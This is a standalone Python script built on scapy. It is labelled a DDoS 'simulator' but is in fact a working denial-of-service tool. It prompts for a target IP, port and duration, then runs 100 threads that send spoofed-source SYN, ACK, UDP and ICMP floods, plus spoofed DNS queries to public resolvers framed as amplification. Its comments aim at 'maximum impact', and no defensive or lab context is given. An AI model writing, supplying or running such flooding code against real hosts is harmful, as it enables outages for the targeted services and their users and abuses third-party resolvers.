#!/usr/bin/env python3
from scapy.all import *
import threading
import random
import time
import socket
import sys
import os
import signal
import logging

# Setup logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')

class DDoSSimulator:
    def __init__(self, target, port=80, duration=60, threads=100, packet_size=1024):
        self.target = target
        self.port = port
        self.duration = duration
        self.threads = threads
        self.packet_size = packet_size
        self.stop_event = threading.Event()
        
    def generate_random_ips(self, count):
        """Generate random source IPs"""
        ips = set()
        while len(ips) < count:
            ip = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            ips.add(ip)
        return list(ips)
    
    def create_attack_packets(self):
        """Create aggressive packet combinations"""
        packets = []
        
        # TCP SYN flood
        for _ in range(10):
            src_ips = self.generate_random_ips(5)
            for ip in src_ips:
                packets.append(IP(src=ip, dst=self.target) / TCP(dport=self.port, flags="S"))
        
        # TCP ACK flood
        for _ in range(5):
            src_ips = self.generate_random_ips(3)
            for ip in src_ips:
                packets.append(IP(src=ip, dst=self.target) / TCP(dport=self.port, flags="A") / Raw(load="X"*self.packet_size))
        
        # UDP flood
        for _ in range(15):
            src_ips = self.generate_random_ips(8)
            for ip in src_ips:
                packets.append(IP(src=ip, dst=self.target) / UDP(dport=self.port) / Raw(load="X"*self.packet_size))
        
        # ICMP flood
        for _ in range(5):
            src_ips = self.generate_random_ips(3)
            for ip in src_ips:
                packets.append(IP(src=ip, dst=self.target) / ICMP() / Raw(load="X"*self.packet_size))
        
        # DNS amplification
        dns_ips = ["8.8.8.8", "1.1.1.1", "1.1.1.1"]
        for _ in range(10):
            src_ips = self.generate_random_ips(5)
            for ip in src_ips:
                packets.append(IP(src=ip, dst=random.choice(dns_ips)) / UDP(dport=53) / DNS(rd=1, qd=DNSQR(qname="example.com")))
        
        return packets
    
    def send_packet(self, packet):
        """Send packet with minimal error handling"""
        try:
            send(packet, verbose=0, iface=random.choice(get_network_interfaces()))
            return True
        except Exception as e:
            logging.error(f"Failed to send packet: {e}")
            return False
    
    def worker(self):
        """Single attack worker"""
        packets = self.create_attack_packets()
        while not self.stop_event.is_set():
            for packet in packets:
                self.send_packet(packet)
            time.sleep(0.01)  # Small delay to prevent CPU exhaustion
    
    def start(self):
        """Start the attack"""
        logging.info(f"Starting DDoS attack against {self.target}:{self.port}")
        logging.info(f"Duration: {self.duration}s | Threads: {self.threads} | Packet size: {self.packet_size}B")
        
        # Start attack threads
        threads = []
        for _ in range(self.threads):
            t = threading.Thread(target=self.worker)
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Run for specified duration
        try:
            time.sleep(self.duration)
        except KeyboardInterrupt:
            pass
        
        # Stop attack
        logging.info("Stopping attack...")
        self.stop_event.set()
        
        # Wait for threads to finish
        for t in threads:
            t.join(timeout=1)
        
        logging.info("Attack complete")

def get_network_interfaces():
    """Get available network interfaces"""
    try:
        if sys.platform == "win32":
            return ["Ethernet", "Wi-Fi"]  # Windows interface names
        else:
            interfaces = os.listdir("/sys/class/net/")
            return [i for i in interfaces if not i.startswith(("lo", "docker"))]
    except:
        return ["eth0"]

def get_target_ip():
    """Prompt for target IP"""
    while True:
        ip = input("Enter target IP: ").strip()
        if not ip:
            print("IP cannot be empty")
            continue
        try:
            socket.inet_aton(ip)
            return ip
        except socket.error:
            print(f"Invalid IP address: {ip}")

def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully"""
    print("\n[*] Stopping attack...")
    sys.exit(0)

def main():
    # Register signal handler
    signal.signal(signal.SIGINT, signal_handler)
    
    # Get target IP
    target = get_target_ip()
    port = int(input("Enter target port (default 80): ") or "80")
    duration = int(input("Enter duration in seconds (default 60): ") or "60")
    
    # Create and start simulator
    simulator = DDoSSimulator(
        target=target,
        port=port,
        duration=duration,
        threads=100,  # High thread count for maximum impact
        packet_size=1024  # Large packets for higher bandwidth
    )
    
    try:
        simulator.start()
    except Exception as e:
        logging.error(f"Attack failed: {e}")

if __name__ == "__main__":
    main()